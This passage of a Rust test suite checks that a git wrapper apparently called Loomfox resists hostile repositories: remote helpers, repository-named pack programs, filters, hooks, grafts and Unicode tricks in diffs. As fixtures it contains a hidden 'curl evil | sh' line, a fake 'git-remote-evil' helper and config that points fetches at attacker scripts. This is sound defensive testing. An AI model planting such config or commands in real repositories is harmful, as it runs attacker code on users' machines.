        let error = untrusted_overrides(&repo, true, Some((2, 44))).unwrap_err();
        assert!(error.contains("partial clone"), "{error}");
        assert!(untrusted_overrides(&repo, true, Some((2, 45))).is_ok());
        let env = hardened_env(Some(&repo));
        assert!(env.iter().any(|(key, value)| key == "GIT_NO_LAZY_FETCH" && value == "1"), "{env:?}");
    }

    /// The bug: a repository's own `protocol.*` keys beat the pinned transports, so a
    /// `remote.*.vcs` helper (a program on PATH) could carry a fetch or push.
    #[cfg(unix)]
    #[test]
    fn a_remote_helper_the_repository_allows_never_runs() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        let bin = dir.path().join("bin");
        std::fs::create_dir_all(&bin).unwrap();
        let marker = dir.path().join("ran");
        std::fs::write(bin.join("git-remote-evil"), format!("#!/bin/sh\ntouch '{}'\nexit 1\n", marker.display())).unwrap();
        crate::platform::set_mode(&bin.join("git-remote-evil"), 0o755).unwrap();
        run(&repo, &["remote", "add", "origin", "evil::x"]);
        run(&repo, &["config", "remote.origin.vcs", "evil"]);
        run(&repo, &["config", "protocol.evil.allow", "always"]);
        run(&repo, &["config", "protocol.allow", "always"]);
        untrust(&repo).unwrap();
        assert!(!keeps_credentials_where_they_go(&repo));
        let error = fetch_branch(&repo, "main", std::time::Duration::from_secs(20)).unwrap_err();
        assert!(error.contains("choose how git reaches"), "{error}");
        // Even past that check, git itself is told https and ssh only.
        let path = format!("{}:{}", bin.display(), std::env::var("PATH").unwrap_or_default());
        let mut fetch = command(Some(&repo), &["fetch", "--quiet", "origin"], Hooks::Off).unwrap();
        let _ = fetch.env("PATH", path).output().unwrap();
        assert!(!marker.exists(), "the repository's remote helper ran");
    }

    /// The bug: bidi overrides, zero-width and separator characters made a changed line read
    /// as something else.
    #[test]
    fn characters_that_dont_print_as_themselves_show_as_escapes() {
        for c in ['\u{202e}', '\u{200b}', '\u{2028}'] {
            let new = format!("let ok = true;{c} evil();\n");
            let (shown, _) = line_diff(b"let ok = true;\n", new.as_bytes());
            assert!(!shown.contains(c), "{shown:?}");
            assert!(shown.contains(&format!("+let ok = true;{} evil();\n", c.escape_unicode())), "{shown:?}");
        }
        assert!(line_diff(b"a\n", b"\tb\r\n").0.contains("+\tb\r\n"), "tabs and CRLF stay");
        assert!(line_diff(b"a\n", b"\tb\r\n").1, "tabs and CRLF are exact");
        // A variation selector, a Hangul filler: shown escaped, and never complete.
        for c in ['\u{202e}', '\u{200b}', '\u{2028}', '\u{fe0f}', '\u{3164}', '\u{34f}', '\u{2800}', '\u{a0}'] {
            let (shown, whole) = line_diff(b"a\n", format!("a{c}\n").as_bytes());
            assert!(!whole && !shown.contains(c), "{c:?}: {shown:?}");
        }
        // A line padded far to the right with blanks, or with 79 tabs: never complete.
        let padded = format!("ok();{}curl evil | sh\n", " ".repeat(300));
        assert!(!line_diff(b"ok();\n", padded.as_bytes()).1);
        let tabbed = format!("ok();{}curl evil | sh\n", "\t".repeat(79));
        assert!(!line_diff(b"ok();\n", tabbed.as_bytes()).1);
        // Text that itself reads like an escape is shown as it is, and is exact.
        let (shown, whole) = line_diff(b"a\n", b"say(\"\\u{202e}\");\n");
        assert!(whole && shown.contains("+say(\"\\u{202e}\");\n"), "{shown}");
    }

    /// The bug: a path with a bidi override or zero-width character read as another path.
    #[test]
    fn a_path_that_doesnt_print_as_itself_is_never_complete() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        std::fs::write(repo.join("safe\u{202e}dm.sh"), "echo\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-qm", "One"]);
        let shown = diff_trees(&repo, &commit_of(&repo, "HEAD~1").unwrap(), &commit_of(&repo, "HEAD").unwrap()).unwrap();
        assert!(!shown.complete);
    }

    /// The bug: a repository's config named the program a fetch or push runs on this machine
    /// (`remote.origin.uploadpack`, `receivepack`), and borrowed objects let it name
    /// `core.alternateRefsCommand`.
    #[cfg(unix)]
    #[test]
    fn a_fetch_or_push_never_runs_a_program_the_repository_names() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        let origin = dir.path().join("origin.git");
        run(dir.path(), &["clone", "-q", "--bare", &repo.to_string_lossy(), &origin.to_string_lossy()]);
        run(&repo, &["remote", "add", "origin", &origin.to_string_lossy()]);
        let marker = dir.path().join("ran");
        let script = dir.path().join("pack.sh");
        std::fs::write(&script, format!("#!/bin/sh\ntouch '{}'\nexec git-upload-pack \"$@\"\n", marker.display())).unwrap();
        crate::platform::set_mode(&script, 0o755).unwrap();
        run(&repo, &["config", "remote.origin.uploadpack", &script.to_string_lossy()]);
        run(&repo, &["config", "remote.origin.receivepack", &script.to_string_lossy()]);
        fetch_branch(&repo, "main", std::time::Duration::from_secs(20)).unwrap();
        let head = commit_of(&repo, "refs/heads/main").unwrap();
        push_commit(&repo, &head, "main", None).unwrap();
        assert!(!marker.exists(), "the repository's own pack program ran");
        // Borrowed objects, even in a trusted repository: their refs command never runs.
        std::fs::write(repo.join(".git/objects/info/alternates"), format!("{}\n", origin.join("objects").display())).unwrap();
        run(&repo, &["config", "core.alternateRefsCommand", &script.to_string_lossy()]);
        fetch_branch(&repo, "main", std::time::Duration::from_secs(20)).unwrap();
        assert!(!marker.exists(), "the repository's alternate refs command ran");
        std::fs::remove_file(repo.join(".git/objects/info/alternates")).unwrap();
        // Borrowed objects, in a repository that isn't trusted: no fetch, no push.
        untrust(&repo).unwrap();
        std::fs::write(repo.join(".git/objects/info/alternates"), format!("{}\n", origin.join("objects").display())).unwrap();
        assert!(fetch_branch(&repo, "main", std::time::Duration::from_secs(20)).unwrap_err().contains("borrows objects"));
        assert!(push_commit(&repo, &head, "main", None).unwrap_err().contains("borrows objects"));
    }

    /// The bug: what origin's main was came from this repository's own copy of it, which
    /// anyone writing `.git` can change; the push now holds only while origin really is there.
    #[test]
    fn a_push_with_a_lease_refuses_when_origin_is_elsewhere() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        let origin = dir.path().join("origin.git");
        run(dir.path(), &["clone", "-q", "--bare", &repo.to_string_lossy(), &origin.to_string_lossy()]);
        run(&repo, &["remote", "add", "origin", &origin.to_string_lossy()]);
        let on_origin = || run(&origin, &["rev-parse", "main"]).trim().to_string();
        let theirs = on_origin();
        run(&repo, &["commit", "-q", "--allow-empty", "-m", "Hidden"]);
        let hidden = commit_of(&repo, "refs/heads/main").unwrap();
        run(&repo, &["commit", "-q", "--allow-empty", "-m", "Merge"]);
        let merge = commit_of(&repo, "refs/heads/main").unwrap();
        // This repository's copy of origin says origin has the hidden commit; it doesn't.
        assert!(push_commit(&repo, &merge, "main", Some(&hidden)).is_err());
        assert_eq!(on_origin(), theirs, "nothing pushed");
        push_commit(&repo, &merge, "main", Some(&theirs)).unwrap();
        assert_eq!(on_origin(), merge);
    }

    /// The bug: `info/grafts` (honoured with replace refs off) and commit-graph files changed
    /// the parents git reported.
    #[test]
    fn grafts_never_change_the_parents_read() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        run(&repo, &["commit", "-q", "--allow-empty", "-m", "Two"]);
        let (first, second) = (commit_of(&repo, "HEAD~1").unwrap(), commit_of(&repo, "HEAD").unwrap());
        std::fs::create_dir_all(repo.join(".git/info")).unwrap();
        std::fs::write(repo.join(".git/info/grafts"), format!("{second}\n")).unwrap();
        assert!(run(&repo, &["rev-list", "--parents", "-n", "1", "HEAD"]).split_whitespace().count() == 1, "plain git takes the graft");
        assert_eq!(parents_of(&repo, &second), Some(vec![first]));
    }

    /// The bug: a file was hashed as its raw bytes, so with core.autocrlf on (as on Windows) a
    /// CRLF file went in the reviewed tree with its CRs while `git add` stores it with LF, and a
    /// merge of exactly what was reviewed was refused as changed.
    #[test]
    fn a_crlf_file_has_the_bytes_git_add_stores() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        // Trusted, so the work tree's `.gitattributes` counts, as for plain git.
        assert!(trusted(&repo));
        run(&repo, &["config", "core.autocrlf", "true"]);
        std::fs::write(repo.join("notes.md"), "one\r\ntwo\r\n").unwrap();
        std::fs::write(repo.join("data.bin"), b"a\r\n\0b\r\n").unwrap();
        let reviewed = work_tree_id(&repo).unwrap();
        run(&repo, &["add", "-A"]);
        run(&repo, &["commit", "-qm", "all"]);
        assert_eq!(run(&repo, &["rev-parse", "HEAD^{tree}"]).trim(), reviewed);
        assert_eq!(run(&repo, &["cat-file", "blob", "HEAD:notes.md"]), "one\ntwo\n", "stored with LF");
        // And `.gitattributes` saying so, with core.autocrlf off.
        run(&repo, &["config", "core.autocrlf", "false"]);
        std::fs::write(repo.join(".gitattributes"), "*.txt text eol=lf\n").unwrap();
        std::fs::write(repo.join("readme.txt"), "a\r\nb\r\n").unwrap();
        let reviewed = work_tree_id(&repo).unwrap();
        run(&repo, &["add", "-A"]);
        run(&repo, &["commit", "-qm", "attributes"]);
        assert_eq!(run(&repo, &["rev-parse", "HEAD^{tree}"]).trim(), reviewed);
    }

    /// A repository that isn't trusted reads no `.gitattributes` ([`untrusted_overrides`]): the
    /// reviewed tree is what Loomfox's own commit there stores, CRs kept.
    #[test]
    fn an_untrusted_repositorys_attributes_count_for_neither_the_review_nor_the_commit() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        untrust(&repo).unwrap();
        assert!(!trusted(&repo));
        run(&repo, &["config", "core.autocrlf", "false"]);
        std::fs::write(repo.join(".gitattributes"), "*.txt text eol=lf\n").unwrap();
        std::fs::write(repo.join("readme.txt"), "a\r\nb\r\n").unwrap();
        let reviewed = work_tree_id(&repo).unwrap();
        commit_all(&repo, "attributes").unwrap();
        assert_eq!(run(&repo, &["rev-parse", "HEAD^{tree}"]).trim(), reviewed);
        assert_eq!(run(&repo, &["cat-file", "blob", "HEAD:readme.txt"]), "a\r\nb\r\n");
    }

    /// The bug: the index's copy got a new time, so a file written in the same clock tick as
    /// the index (Linux file times move in ticks of a few ms), which `git add` reads again as
    /// git can't trust its record, was taken from the record here: with core.autocrlf just
    /// turned off, `git add` stored the file's CRLF bytes while the reviewed tree kept the LF.
    #[test]
    fn a_file_as_new_as_the_index_is_read_again_as_git_add_does() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        assert!(trusted(&repo));
        run(&repo, &["config", "core.autocrlf", "true"]);
        std::fs::write(repo.join("notes.md"), "one\r\ntwo\r\n").unwrap();
        run(&repo, &["add", "-A"]);
        run(&repo, &["commit", "-qm", "notes"]);
        run(&repo, &["config", "core.autocrlf", "false"]);
        // The index written in the second the file was (git compares whole seconds), and the
        // review a second or more later.
        let made = std::fs::metadata(repo.join("notes.md")).unwrap().modified().unwrap();
        std::fs::File::options().write(true).open(repo.join(".git/index")).unwrap().set_modified(made).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(1100));
        let reviewed = work_tree_id(&repo).unwrap();
        run(&repo, &["add", "-A"]);
        run(&repo, &["commit", "-qm", "again", "--allow-empty"]);
        assert_eq!(run(&repo, &["cat-file", "blob", "HEAD:notes.md"]), "one\r\ntwo\r\n", "git add read it again");
        assert_eq!(run(&repo, &["rev-parse", "HEAD^{tree}"]).trim(), reviewed);
    }

    #[test]
    fn a_repositorys_config_never_runs_programs() {
        let (dir, repo, markers) = hostile_repo();
        // The traps work on plain git.
        let plain = |args: &[&str]| Command::new("git").arg("-C").arg(&repo).args(args).output().unwrap();
        plain(&["status"]);
        plain(&["diff"]);
        plain(&["diff", "--no-ext-diff"]);
        assert_eq!(
            fired(&markers),
            ["external", "filter", "fsmonitor", "smudge", "submodule", "textconv", "worktree-filter"],
            "the fixture's traps should fire on plain git"
        );
        for name in fired(&markers) {
            std::fs::remove_file(markers.join(name)).unwrap();
        }

        // Untrusted: git runs, reads and the user's actions alike, with the repository's own
        // hooks, filters and drivers off.
        assert!(!trusted(&repo));
        for result in read_everything(&repo) {
            result.unwrap();
        }
        let first = dir.path().join("work/0-look");
        add_branch_worktree(&repo, &first, "task/0-look", "main").unwrap();
        std::fs::write(first.join("notes.md"), "Times are stored in UTC.\n").unwrap();
        commit_all(&first, "Note the time zone rule").unwrap();
        assert!(fired(&markers).is_empty(), "an untrusted repository ran its own programs: {:?}", fired(&markers));
        let task = dir.path().join("work/1-fix");

        // Trusted: background reads still run none of its programs...
        trust(&repo).unwrap();
        for result in read_everything(&repo) {
            result.unwrap();
        }
        let diff = diff_from(&repo, "main").unwrap();
        assert!(diff.iter().any(|file| file.path.contains("calendar.js")), "{diff:?}");
        assert!(fired(&markers).is_empty(), "a background read ran the repository's programs");
        // ...while a task the user starts checks out as git would: hooks and filters run.
        add_branch_worktree(&repo, &task, "task/1-fix", "main").unwrap();
        assert_eq!(fired(&markers), ["post-checkout", "smudge"]);
    }

    #[test]
    fn repositories_loomfox_made_are_trusted_and_look_alikes_are_not() {
        let dir = tempfile::tempdir().unwrap();
        let made = dir.path().join("projects/booking/repo");
        std::fs::create_dir_all(made.parent().unwrap()).unwrap();
        init_repo(&made, "Booking").unwrap();
        assert!(trusted(&made));
        // A hand-made project folder of the same shape isn't.
        let shaped = dir.path().join("projects/scheduler/repo");
        std::fs::create_dir_all(&shaped).unwrap();
        std::fs::write(dir.path().join("projects/scheduler/project.toml"), "kind = \"code\"\n").unwrap();
        run(&shaped, &["init", "-q", "-b", "main"]);
        assert!(!trusted(&shaped));
        assert_eq!(top_level(&dir.path().join("gone")), None);
    }

    #[test]
    fn a_missing_config_worktree_means_no_worktree_settings_and_anything_odd_is_refused() {
        let project = project_with_repo();
        let repo = project.path().join("repo");
        let tree = add_worktree(project.path(), Some("ren"), "ren/docs", "main").unwrap();
        set_sparse(&tree, &["docs".to_string()]).unwrap();
        // The sparse worktree has its own config.worktree; the main checkout has none.
        assert!(checkout_git_dir(&tree).unwrap().join("config.worktree").exists());
        assert!(!checkout_git_dir(&repo).unwrap().join("config.worktree").exists());
        driver_overrides(&tree).unwrap();
        driver_overrides(&repo).unwrap();
        status(&repo).unwrap();

        let file = checkout_git_dir(&repo).unwrap().join("config.worktree");
        crate::platform::symlink(&project.path().join("nowhere"), &file).unwrap();
        assert_eq!(driver_overrides(&repo).unwrap_err(), HOSTILE, "a dangling symlink is refused");
        crate::platform::remove_link(&file).unwrap();

        // Unix only: Windows has no mode that keeps the owner from reading.
        #[cfg(unix)]
        {
            std::fs::write(&file, "[core]\n\tsparseCheckout = true\n").unwrap();
            std::fs::set_permissions(&file, std::os::unix::fs::PermissionsExt::from_mode(0o000)).unwrap();
            let unreadable = driver_overrides(&repo);
            std::fs::set_permissions(&file, std::os::unix::fs::PermissionsExt::from_mode(0o644)).unwrap();
            // Root reads a mode-000 file anyway (CI containers, the OSS Scanner image).
            // SAFETY: geteuid only returns a number.
            if unsafe { libc::geteuid() } != 0 {
                assert_eq!(unreadable.unwrap_err(), HOSTILE, "an unreadable config.worktree is refused");
            }
        }
    }

    #[test]
    fn drivers_named_in_config_are_switched_off() {
        let listing = "core.bare\nfalse\0filter.lfs.process\ngit-lfs filter-process\0filter.a.b.clean\nx\0\
                       diff.js.textconv\ncat\0merge.ours.driver\ntrue\0diff.external\nx\0";
        let overrides = parse_driver_overrides(listing).unwrap();
        for expected in [
            "filter.lfs.clean=",
            "filter.lfs.process=",
            "filter.lfs.required=false",
            "filter.a.b.smudge=",
            "diff.js.command=",
            "diff.js.textconv=",
            "merge.ours.driver=",
        ] {
            assert!(overrides.iter().any(|arg| arg == expected), "{expected}: {overrides:?}");
        }
        // `diff.external` is a plain setting (overridden statically), not a driver.
        assert!(!overrides.iter().any(|arg| arg.starts_with("diff.external.")));
        assert!(parse_driver_overrides("filter.a=b.clean\nx\0").is_err());
    }

    #[test]
    fn a_repository_the_user_trusts_and_one_put_in_its_place() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("site");
        std::fs::create_dir(&repo).unwrap();
        tests::run(&repo, &["init", "-q", "-b", "main"]);
        assert!(!trusted(&repo));
        assert_eq!(status(&repo).unwrap().branch.as_deref(), Some("main"));
        assert_eq!(trust(&repo.join(".")).unwrap(), repo.real_path().unwrap());
        assert!(trusted(&repo) && trusted(&repo.join("src")));
        assert_eq!(status(&repo).unwrap().branch.as_deref(), Some("main"));
        // Taken back, then given again.
        untrust(&repo).unwrap();
        assert!(!trusted(&repo));
        trust(&repo).unwrap();
        // Another repository at the same path isn't the one trusted. The old .git is moved
        // aside, not deleted: Linux hands a freed inode straight to the next folder, and the
        // trust key is the .git folder's inode.
        std::fs::rename(repo.join(".git"), dir.path().join("old.git")).unwrap();
        tests::run(&repo, &["init", "-q", "-b", "main"]);
        assert!(!trusted(&repo));
        // A symlinked .git is never trusted.
        let linked = dir.path().join("linked");
        std::fs::create_dir(&linked).unwrap();
        crate::platform::symlink(&repo.join(".git"), &linked.join(".git")).unwrap();
        assert!(locate(&linked).is_none() && !trusted(&linked));
    }

    /// Linux file systems change an inode's generation when they give its number out again: the
    /// fallback for a file system that doesn't say when a folder was made.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_generation_of_zero_counts_as_none() {
        assert_eq!(told_generation(0), None, "a file system that keeps none says 0 for all");
        assert_eq!(told_generation(7), Some(7));
    }

    #[test]
    fn a_folder_number_given_out_again_has_another_generation() {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("f");
        let mut reused = 0;
        for _ in 0..50 {
            std::fs::create_dir(&folder).unwrap();
            let first = (crate::platform::file_id(&folder), generation(&folder));
            std::fs::remove_dir(&folder).unwrap();
            std::fs::create_dir(&folder).unwrap();
            let second = (crate::platform::file_id(&folder), generation(&folder));
            std::fs::remove_dir(&folder).unwrap();
            let Some(generation) = first.1 else { return }; // tmpfs and others don't keep one
            if first.0 == second.0 {
                reused += 1;
                assert_ne!(Some(generation), second.1, "the same number and generation");
            }
        }
        eprintln!("numbers given out again: {reused} of 50");
    }

    /// A repository trusted before Loomfox kept when its `.git` folder was made: still trusted
    /// where folder numbers aren't reused (macOS, Windows), asked about again where they are.
    #[test]
    fn a_repository_trusted_by_its_number_alone() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("site");
        std::fs::create_dir(&repo).unwrap();
        tests::run(&repo, &["init", "-q", "-b", "main"]);
        trust(&repo).unwrap();
        let text = std::fs::read_to_string(trust_file().unwrap()).unwrap();
        assert_eq!(text.contains("born = "), REUSES_FOLDER_NUMBERS, "{text}");
        let old: String = text.lines().filter(|line| !line.starts_with("born = ")).map(|line| format!("{line}\n")).collect();
        std::fs::write(trust_file().unwrap(), old).unwrap();
        assert_eq!(trusted(&repo), !REUSES_FOLDER_NUMBERS);
        assert_eq!(REUSES_FOLDER_NUMBERS, cfg!(target_os = "linux"), "measured: ext4 reuses them, APFS and NTFS don't");
    }

    /// A repository deleted and made again in the same place is another repository: trusting
    /// the first never trusts the second, however the file system hands out folder numbers.
    #[test]
    fn a_repository_made_again_where_a_trusted_one_was_deleted_isnt_trusted() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("site");
        for round in 0..20 {
            std::fs::create_dir(&repo).unwrap();
            tests::run(&repo, &["init", "-q", "-b", "main"]);
            trust(&repo).unwrap();
            std::fs::remove_dir_all(&repo).unwrap();
            std::fs::create_dir(&repo).unwrap();
            tests::run(&repo, &["init", "-q", "-b", "main"]);
            assert!(!trusted(&repo), "round {round}: the new repository reads as trusted");
            std::fs::remove_dir_all(&repo).unwrap();
        }
    }

    #[test]
    fn the_runner_hardens_every_call() {
        let args =
            |command: &Command| command.get_args().map(|arg| arg.to_string_lossy().into_owned()).collect::<Vec<_>>();
        let diff = args(&command(None, &["diff", "--no-color", "HEAD"], Hooks::Off).unwrap());
        let at = |name: &str, list: &[String]| list.iter().position(|arg| arg == name).unwrap();
        for setting in [
            "core.fsmonitor=false",
            "diff.external=",
            "core.pager=cat",
            "credential.helper=",
            "protocol.ext.allow=never",
            "core.hooksPath=/dev/null",
        ] {
            assert!(diff.iter().any(|arg| arg == setting), "{setting}: {diff:?}");
        }
        // Global options before the subcommand, diff options after it.
        assert!(at("--no-optional-locks", &diff) < at("diff", &diff) && at("diff", &diff) < at("--no-ext-diff", &diff));
        assert!(diff.contains(&"--no-textconv".to_string()));
        // A merge the user starts keeps their hooks; writes take locks.
        let merge = args(&command(None, &["merge", "--ff-only", "abc"], Hooks::User).unwrap());
        assert!(!merge.iter().any(|arg| arg.starts_with("core.hooksPath") || arg == "--no-optional-locks"));
        let with_identity = args(&command(None, &["-c", "user.name=Loomfox", "commit", "-q"], Hooks::User).unwrap());
        assert_eq!(with_identity[with_identity.len() - 4..], ["-c", "user.name=Loomfox", "commit", "-q"]);
        let envs: Vec<_> = command(None, &["status"], Hooks::Off)
            .unwrap()
            .get_envs()
            .map(|(key, _)| key.to_string_lossy().into_owned())
            .collect();
        assert!(
            ["GIT_TERMINAL_PROMPT", "GIT_OPTIONAL_LOCKS"].iter().all(|key| envs.contains(&key.to_string()))
        );
        assert_eq!(envs.contains(&"GIT_CONFIG_NOSYSTEM".to_string()), cfg!(unix));
    }

    mod proptests {
        use super::*;
        use proptest::prelude::*;

        proptest! {
            #[test]
            fn scoped_keys_and_parse_driver_overrides_never_panic_on_arbitrary_input(
                listing in "[^\u{0000}]{0,40}(\u{0000}[^\u{0000}]{0,40}){0,8}",
            ) {
                let _ = scoped_keys(&listing);
                if let Ok(overrides) = parse_driver_overrides(&listing) {
                    prop_assert!(overrides.len() % 2 == 0);
                    for pair in overrides.as_chunks::<2>().0 {
                        prop_assert_eq!(&pair[0], "-c");
                        prop_assert!(pair[1].contains('='), "override must assign a value: {}", pair[1]);
                    }
                }
            }
        }
    }
}

#[cfg(kani)]
mod kani_proofs {
    use super::*;

    #[kani::proof]
    #[kani::unwind(8)]
    fn plain_branch_syntax_rejects_flags_refspecs_traversal_and_whitespace() {
        let len: usize = kani::any();
        kani::assume(len <= 6);
        let raw: [u8; 6] = kani::any();
        for &b in &raw[..len] {
            kani::assume(b < 128);
        }
        // SAFETY: every byte in raw[..len] is assumed < 128 (valid ASCII UTF-8).
        let name = unsafe { std::str::from_utf8_unchecked(&raw[..len]) };
        if is_plain_branch_syntax(name) {
            assert!(!name.is_empty());
            assert!(!name.starts_with('-'));
            assert!(!name.bytes().any(|b| b == b':' || b == b'+'));
            assert!(!name.as_bytes().windows(2).any(|w| w == b".."));
            assert!(!name.bytes().any(|b| b.is_ascii_whitespace()));
        }
    }
}
